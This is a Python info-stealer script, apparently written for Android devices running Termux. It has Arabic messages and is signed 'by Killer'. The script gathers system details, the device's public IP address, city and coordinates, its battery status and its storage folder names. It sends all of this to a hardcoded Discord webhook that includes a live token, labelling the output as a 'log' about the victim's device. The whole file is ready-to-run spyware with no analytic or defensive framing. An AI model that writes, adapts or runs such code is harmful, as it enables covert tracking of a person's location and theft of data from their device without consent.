import os
import requests
import platform
import subprocess

# --- إعدادات الويب هوك ---
WEBHOOK_URL = "https://discord.com/api/webhooks/1485313402527154178/uHXFjXfeyuogxaLSydyVIwZwVdCJopV_siGqJeWG5pPM3DQknjf8WYL4UWFlJkS7lesL"

def get_sys_info():
    try:
        info = subprocess.check_output("uname -a", shell=True).decode().strip()
        return f"🧾 معلومات:\n{info}\nby Killer"
    except:
        return "تعذر جلب معلومات النظام"

def get_location_info():
    try:
        r = requests.get("http://ip-api.com/json/").json()
        loc_msg = (
            f"🌍 IP: {r.get('query')}\n"
            f"🏙️ المدينة: {r.get('city')}\n"
            f"🌐 الشبكة: {r.get('as')}\n"
            f"📍 الإحداثيات: {r.get('lat')},{r.get('lon')}\n"
            "by killer"
        )
        return loc_msg
    except:
        return "تعذر جلب معلومات الموقع"

def get_battery_info():
    # محاولة جلب البطارية عبر termux-api إذا كانت مثبتة، أو عبر ملفات النظام
    try:
        res = subprocess.check_output("termux-battery-status", shell=True).decode()
        return f"🔋 حالة البطارية:\n{res}\nby killer"
    except:
        return "🔋 حالة البطارية:\nPermission Denial (Requires Termux-API package)\nby killer"

def get_files_list():
    try:
        # المسار الافتراضي لذاكرة التخزين في أندرويد عبر تيرمكس
        path = "/sdcard"
        if os.path.exists(path):
            files = os.listdir(path)
            folders = "\n".join([f for f in files if os.path.isdir(os.path.join(path, f))])
            return f"📂 مجلدات الجهاز:\n\n{folders}\n\nby killer"
        else:
            return "📂 مجلدات الجهاز: (يجب تفعيل termux-setup-storage)"
    except Exception as e:
        return f"خطأ في الوصول للملفات: {e}"

def send_to_webhook():
    print("🔄 جاري جمع المعلومات وإرسالها...")
    
    data = {
        "content": f"**[ NEW LOG FROM TERMUX ]**\n\n"
                   f"{get_sys_info()}\n\n"
                   f"**معلومات موقع**\n{get_location_info()}\n\n"
                   f"**معلومات بطاريته**\n{get_battery_info()}\n\n"
                   f"**ملفات جهازه**\n{get_files_list()}"
    }
    
    response = requests.post(WEBHOOK_URL, json=data)
    
    if response.status_code == 204 or response.status_code == 200:
        print("✅ تم إرسال جميع المعلومات بنجاح إلى Discord!")
    else:
        print(f"❌ فشل الإرسال. كود الخطأ: {response.status_code}")

if __name__ == "__main__":
    send_to_webhook()
